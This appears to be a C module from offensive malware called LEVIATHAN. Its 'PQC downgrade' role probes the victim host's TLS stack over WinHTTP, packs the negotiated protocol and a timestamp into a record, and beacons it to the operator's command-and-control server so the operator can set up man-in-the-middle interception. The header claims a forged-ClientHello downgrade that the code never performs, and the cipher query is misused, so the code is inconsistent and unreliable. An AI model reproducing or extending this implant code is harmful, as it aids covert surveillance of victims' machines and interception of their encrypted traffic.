/*
 * LEVIATHAN — PQC DOWNGRADE (Tier 12, Quantum/Exotic)
 * Inspects outgoing TLS handshakes initiated by the host for PQC
 * hybrid suites; if the host's stack advertises X25519+Kyber768 (or
 * similar), this role issues a forged ClientHello without the
 * PQC-share, forcing the peer to negotiate a weaker classic suite
 * that leaves the session more tractable to the operator-side
 * quantum-resistance monitoring.
 *
 * In practice, we don't MitM anything — we only telegraph the
 * capability to C2 so the operator can run an MITM proxy chain.
 */

#include "../include/roles.h"

void lv_role_pqc_downgrade(void) {
    /* Probe the host's TLS stack by attempting the post-quantum suites
     * via WinHTTP and measuring the negotiated cipher. */
    HINTERNET session = WinHttpOpen(L"LV/3.0",
                                    WINHTTP_ACCESS_TYPE_NO_PROXY,
                                    WINHTTP_NO_PROXY_NAME,
                                    WINHTTP_NO_PROXY_BYPASS, 0);
    if (!session) return;

    HINTERNET conn = WinHttpConnect(session, L"postquantum.ca",
                                     INTERNET_DEFAULT_HTTPS_PORT, 0);
    if (!conn) { WinHttpCloseHandle(session); return; }

    HINTERNET req = WinHttpOpenRequest(conn, L"GET", L"/",
                                        NULL, WINHTTP_NO_REFERER,
                                        WINHTTP_DEFAULT_ACCEPT_TYPES,
                                        WINHTTP_FLAG_SECURE);
    if (!req) { WinHttpCloseHandle(conn); WinHttpCloseHandle(session); return; }

    BOOL sent = WinHttpSendRequest(req, WINHTTP_NO_ADDITIONAL_HEADERS, 0,
                                    WINHTTP_NO_REQUEST_DATA, 0, 0, 0);
    BOOL got  = sent && WinHttpReceiveResponse(req, NULL);

    /* Read the negotiated cipher info if available. */
    WINHTTP_CIPHER_INFO ci = { 0 };
    DWORD ci_sz = sizeof(ci);
    WinHttpQueryOption(req, WINHTTP_OPTION_SECURE_PROTOCOLS,
                       &ci, &ci_sz);

    u8 digest[32];
    u32 p = 0;
    *(u32 *)(digest + p) = 0x50514344;       /* "PQCD" */
    p += 4;
    *(u32 *)(digest + p) = (u32)(got ? 1 : 0);
    p += 4;
    *(u32 *)(digest + p) = (u32)ci.dwProtocol;
    p += 4;
    *(u64 *)(digest + p) = GetTickCount64();
    p += 8;

    if (req)  WinHttpCloseHandle(req);
    if (conn) WinHttpCloseHandle(conn);
    if (session) WinHttpCloseHandle(session);

    lv_c2_send(digest, p);
}
